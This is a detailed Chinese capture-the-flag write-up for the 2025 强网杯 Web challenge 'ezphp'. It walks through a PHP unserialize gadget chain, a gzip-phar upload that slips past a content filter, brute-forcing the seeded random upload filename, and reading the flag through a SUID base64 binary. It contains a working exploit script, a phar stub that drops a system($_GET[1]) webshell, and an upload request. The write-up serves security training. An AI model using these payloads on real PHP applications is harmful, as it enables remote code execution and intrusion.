---
赛事: 强网杯（第九届）
年份: 2025
阶段: 初赛
题目: ezphp
方向: Web
来源: https://www.cnblogs.com/LAMENTXU/articles/19156437, https://blog.xmcve.com/2025/10/20/强网杯S9-Polaris战队Writeup/, https://blog.wm-team.cn/index.php/archives/87/
抓取时间: 2026-12-13
完整度: 完整
---

# ezphp / Web

## 题面
> real ez php
> writeup需要详细的分析调试过程及截图

## 分析

### 1. 源码结构
`index.php` 本体是 `eval(base64_decode(...))`，base64 解开后大致是：

```php
function generateRandomString($length = 8) { ... rand() ... }

class test {
    public $readflag;
    public $f;
    public $key;
    // 匿名类 / 内部类（PHP 7.4 的 class@anonymous）
    public function __wakeup() { phpinfo(); }
    public function __destruct() {
        $func = $this->f;
        $GLOBALS['filename'] = $this->readflag;
        if ($this->key == 'class')      new $func();
        elseif ($this->key == 'func')   $func();
        else                            highlight_file('index.php');
    }
}

$ser = $_GET['land'] ?? 'O:4:"test":0:{}';
@unserialize($ser);
```

匿名类的构造函数（在 `isset($_FILES['file']) && $_FILES['file']['error'] == 0` 时触发）：

```php
$time     = date('Hi');                       // 分钟粒度，例 "1030"
$filename = $GLOBALS['filename'];
$seed     = $time . intval($filename);        // 时间 + 我们可控的整数
mt_srand($seed);
// 清空 uploads/
$randomStr  = generateRandomString(8);
$newFilename = $time . '.' . $randomStr . '.jpg';
system("cp " . $uploadedFile . " " . $uploadPath);
```

匿名类里还定义了 `readflag()`，它内部声明了**全局函数** `function readflag()`：

```php
function readflag() {
    $file = ...;
    $file_content = file_get_contents("uploads/" . $file);
    if (preg_match('/<\?|\:\/\/|ph|\?\=/i', $file_content)) die(...);
    include("uploads/" . $file);
}
```

### 2. 第一步：读 phpinfo
```http
GET /?land=O:4:"test":2:{s:1:"f";s:7:"phpinfo";s:3:"key";s:4:"func";}
```
`__destruct` 里 `key == 'func'` → `$func()` → `phpinfo()`。确认 PHP 版本 **7.4.33**。

### 3. 第二步：拿到匿名类的类名
PHP 7.4 的 `class@anonymous` 类名格式是

```
class@anonymous\0<文件路径>(<eval 起始行>) : eval()'d code:<eval 内行号>$<序号>
```

本题实例：`class@anonymous\0/var/www/html/index.php(1) : eval()'d code:1$0`
（`eval` 在 index.php 第 1 行，eval 内部所有函数堆在同一"行"，所以行号都是 1。）

LAMENTXU 在 sandbox 里实测到的形态：`class@anonymous/tmp/sandbox.s0-s0;c428,c730/home/.code.tio(2) : eval()'d code...` —— 说明 `\0` 之后是完整路径。

### 4. 第三步：触发匿名类的 readflag，注册全局 readflag()
用 PHP 的**回调数组**语法把「类名 + 方法名」当 callable 传给 `test->f`：

```php
$o2 = new test();
$o2->f   = ['class@anonymous\0/var/www/html/index.php(1) : eval()\'d code:1$0', 'readflag'];
$o2->key = 'func';
```
`$func()` 对数组 callable 等价于静态调用 → 触发匿名类 `readflag()` → 内部的 `function readflag()` 被注册到全局。

### 5. 第四步：绕过文件包含过滤
过滤正则：`preg_match('/<\?|\:\/\/|ph|\?\=/i', $file_content)` —— 同时禁 `<?`、`://`、`ph`、`?=`。所以不能传普通 php 文件。

绕法：**上传 gzip 压缩后的 phar**。PHP 在 include 时会识别 `phar://` 的裸文件名（只要文件名含 `.phar`）并自动解压。但 `ph` 两个字母会命中过滤器 —— 解决办法：**gzip 后把文件名里的一个字母改掉**（010 Editor 改字节，保持压缩包可用），使内容里不出现字面的 `ph`。

phar 的 stub：
```php
<?php system('echo "<?php system($_GET[1]); ?>" > 1.php'); __HALT_COMPILER(); ?>
```

### 6. 第五步：爆破上传后的文件名
文件名 = `$time . '.' . $randomStr . '.jpg'`，其中
- `$time = date('Hi')`（一分钟内固定）；
- `$seed = $time . intval($filename)`，而 `$filename = $GLOBALS['filename'] = $test->readflag`（**我们可控的整数**）；
- `$randomStr = generateRandomString(8)`，底层用的是 `rand()`（**不是 `mt_rand()`**）。

所以：先固定当前 `date('Hi')`，再本地循环 `$filename`，找使 `generateRandomString(8)` 以 `phar` 开头的那一个：

```php
$currentTime = date('Hi');
for ($i = 0; $i < 1000000; $i++) {
    $seed = (int)($currentTime . $i);
    mt_srand($seed);
    srand($seed);
    $rs = generateRandomString(8);
    if (substr($rs, 0, 4) === 'phar') { echo "filename=$i rs=$rs\n"; break; }
}
```

（注意：源码里 `mt_srand($seed)` 之后 `generateRandomString` 用的是 `rand()`，所以本地要 **`srand($seed)` 而不是 `mt_srand`** 才能复现。这是本题最坑的一处。）

### 7. 完整 exp 结构
```php
$o1 = new test();               // 1) 触发匿名类构造：上传文件 + 用我们指定的 filename
$o1->f = 'test';
$o1->key = 'class';
$o1->readflag = $filename;

$o2 = new test();               // 2) 注册全局 readflag()
$o2->f = ['class@anonymous\0/var/www/html/index.php(1) : eval()\'d code:1$0', 'readflag'];
$o2->key = 'func';

$o3 = new test();               // 3) 调全局 readflag() 包含上传的 phar
$o3->f = 'readflag';
$o3->key = 'func';

echo urlencode(serialize([$o1, $o2, $o3]));
```

配合上传：
```python
requests.post(url + "?land=" + pay,
              files={"file": ("phpinfo.phar.gz", open("phpinfo.phar.gz", "rb"), "application/gzip")})
```
（`CURLFile` 里显式声明 `Content-Type: application/gzip`、文件名 `file.txt` 之类都可以。）

### 8. 最后：提权读 /flag
webshell 到手后：
```bash
find / -user root -perm -4000 -print 2>/dev/null     # 找到 base64
base64 /flag | base64 --decode
```

## 脚本
`exp.php`（生成序列化 payload）、`gen_filename.php`（爆破 filename）、`exp.py`（上传 + 发包）。

## flag
```
flag{145f3a7d-5596-4fb3-8092-90c15ebd3171}
```

## 备注
- 三个坑：① 匿名类名里的 `\0` 与 `(1) : eval()'d code:1$0` 格式；② 过滤正则含 `ph`，必须改 gzip 文件名；③ `generateRandomString` 用的是 `rand()` 而不是 `mt_rand()`，本地爆破必须 `srand()`。
- 出题人要求 WP 附「详细的分析调试过程及截图」，说明这题是故意设计成「每步都要动手验证」的。
